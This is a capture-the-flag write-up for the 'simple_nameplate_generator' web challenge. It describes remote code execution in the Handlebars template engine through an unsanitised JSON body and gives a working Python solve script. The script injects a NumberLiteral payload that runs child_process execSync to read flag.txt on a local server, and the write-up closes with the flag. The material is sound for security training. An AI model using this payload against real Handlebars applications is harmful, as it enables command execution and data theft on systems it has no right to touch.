# simple_nameplate_generator

| | |
|---|---|
| **Category** | Web |
| **Difficulty** | Medium |
| **Author** | hzy |
| **Phase** | Wave 2 |

**Challenge Description:**

> So I created this nameplate generator website but I'm not finished with it yet. Hopefully no one breaks my website...

---

## Overview

This exploit involves an RCE exploit in the handlebars engine from `CVE-2026-33937`.
By simply passing a request body without any type sanitisation, clients can send a custom dictionary object that assesses the `NumberLiteral` key to achieve rce via a template injection.

### Solve

```js
import requests
data = {
    "custom": {
    "type": "Program",
    "body": [
      {
        "type": "MustacheStatement",
        "path": {
          "type": "PathExpression",
          "data": False,
          "depth": 0,
          "parts": ["lookup"],
          "original": "lookup",
          "loc": None
        },
        "params": [
          {
            "type": "PathExpression",
            "data": False,
            "depth": 0,
            "parts": [],
            "original": "this",
            "loc": None
          },
          {
            "type": "NumberLiteral",
            "value": "{},{})) + process.getBuiltinModule('child_process').execSync('cat flag.txt').toString() //",
            "original": 1,
            "loc": None
          }
        ],
        "escaped": True,
        "strip": { "open": False, "close": False },
        "loc": None
      }
    ]
  }
}
r = requests.post("http://localhost:3000/nameplate", json=data)
print(r.content)
```

### Flag

```text
GCTF26{gu3s5_th3y_c4nt_handl3_th3se_b4r5}
```
